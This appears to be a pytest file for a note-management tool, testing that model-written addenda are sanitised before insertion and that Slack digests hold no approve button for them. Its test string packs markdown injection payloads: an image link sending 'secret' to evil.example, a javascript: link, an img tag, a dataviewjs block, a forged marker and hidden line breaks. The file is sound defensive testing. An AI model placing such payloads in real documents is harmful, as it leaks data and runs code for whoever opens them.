"""Regressions from the pre-release security review: addenda are model-written and must be inert, and read before approval."""
import pytest
from gardener import slack_notify as sn
from gardener.models import DriftConfig, Proposal
from gardener.propagate import MAX_ADDENDUM, apply_add_addendum, safe_addendum

HOSTILE = ("Done.\r## Injected\r![[Taxes/Return]] ![](https://evil.example/?d=secret) [click](javascript:x) <img src=x> "
           "```dataviewjs\nx\n``` <!-- gardener:addendum:000 -->\u2028## Also")


def test_hostile_text_stays_inside_the_callout_and_does_nothing(tmp_path):
    (tmp_path / "n.md").write_text("Old.\n")
    p = Proposal("a", "add_addendum", "n.md", "r", {"source": "S", "date": "2026-12-10", "text": HOSTILE, "marker": "abc123def456", "frontmatter": None})
    assert apply_add_addendum(str(tmp_path), p) == "applied"
    data = (tmp_path / "n.md").read_bytes()
    out = data.decode()
    assert b"\r" not in data and "\u2028" not in out
    added = [ln for ln in out.split("\n")[1:] if ln and not ln.startswith("<!-- gardener:addendum:abc123def456")]
    assert all(ln.startswith(">") for ln in added), added
    for bad in ("![", "](", "<img", "```", "gardener:addendum:000"):
        assert bad not in out, bad
    assert "`https://evil.example/?d=secret" in out


def test_sanitising_is_idempotent_and_capped_and_keeps_ordinary_text():
    assert safe_addendum("Ships Dec 11, see [[Plan]] (budget < 5k).") == "Ships Dec 11, see [[Plan]] (budget &lt; 5k)."
    once = safe_addendum(HOSTILE)
    assert safe_addendum(once) == once
    assert len(safe_addendum("x" * 5000)) == MAX_ADDENDUM + 1


@pytest.mark.parametrize("confidence", [0.99, 0.4])
def test_slack_offers_no_approve_button_for_addenda(confidence):
    p = Proposal("addendum:n.md<-S.md:abc", "add_addendum", "n.md", "r", {"source": "S", "text": "t", "impact": "updates"}, confidence)
    for opened in (frozenset(), {"addenda:high", "addenda:low"}):
        _, blocks = sn.build_digest_message([p], DriftConfig(), opened=opened)
        ids = [e["action_id"] for b in blocks if b["type"] == "actions" for e in b["elements"]]
        assert "gardener_approve" not in ids and "gardener_reject" in ids
